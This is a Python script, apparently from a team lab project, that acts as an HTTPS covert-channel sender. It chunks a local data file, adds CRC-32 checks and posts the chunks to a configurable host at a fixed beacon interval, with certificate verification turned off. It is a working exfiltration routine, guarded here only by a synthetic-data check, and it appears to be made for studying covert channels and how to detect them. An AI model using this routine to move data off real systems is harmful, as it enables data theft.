"""HTTPS covert-channel sender (Member 3).

Upgrades over the first version:
  * Real TLS (reviewer rec #2): posts over HTTPS to a TLS endpoint. The lab
    cert is self-signed, so certificate verification is disabled for the lab
    only (not something you would do in production).
  * Integrity (reviewer rec #3): each chunk carries a CRC-32; see encoder.py.
  * Configurable target host / port (reviewer rec #5) via config.py.

Lab use only. Refuses to send anything that is not synthetic test data.
"""

from pathlib import Path
import sys
import time

import requests
import urllib3

sys.path.append(str(Path(__file__).resolve().parent.parent))  # repo root
import config  # noqa: E402
from encoder import encode_https  # noqa: E402

# Lab cert is self-signed; silence the expected "unverified HTTPS" warning.
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

INTERVAL = 2.0  # fixed beacon interval; documented as a signature in traffic_signature.md


def _input_path() -> Path:
    root = Path(__file__).resolve().parent.parent
    for candidate in ("fixtures/synthetic_small.json", "data/synthetic_small.json"):
        p = root / candidate
        if p.exists():
            return p
    return root / "fixtures/synthetic_small.json"


def main():
    raw = _input_path().read_bytes()
    assert config.SAFETY_MARKER in raw, "Refusing non-synthetic input"

    scheme = "https" if config.HTTPS_USE_TLS else "http"
    url = f"{scheme}://{config.HTTPS_HOST}:{config.HTTPS_PORT}"

    chunks = encode_https(raw)
    print(f"[*] sending {len(chunks)} chunks to {url}")

    for i, chunk in enumerate(chunks, start=1):
        resp = requests.post(url, json=chunk, verify=False, timeout=5)
        print(f"[+] sent chunk {i}/{len(chunks)} - reply: {resp.json()}")
        if i < len(chunks):
            time.sleep(INTERVAL)

    print("[*] done sending all chunks")


if __name__ == "__main__":
    main()
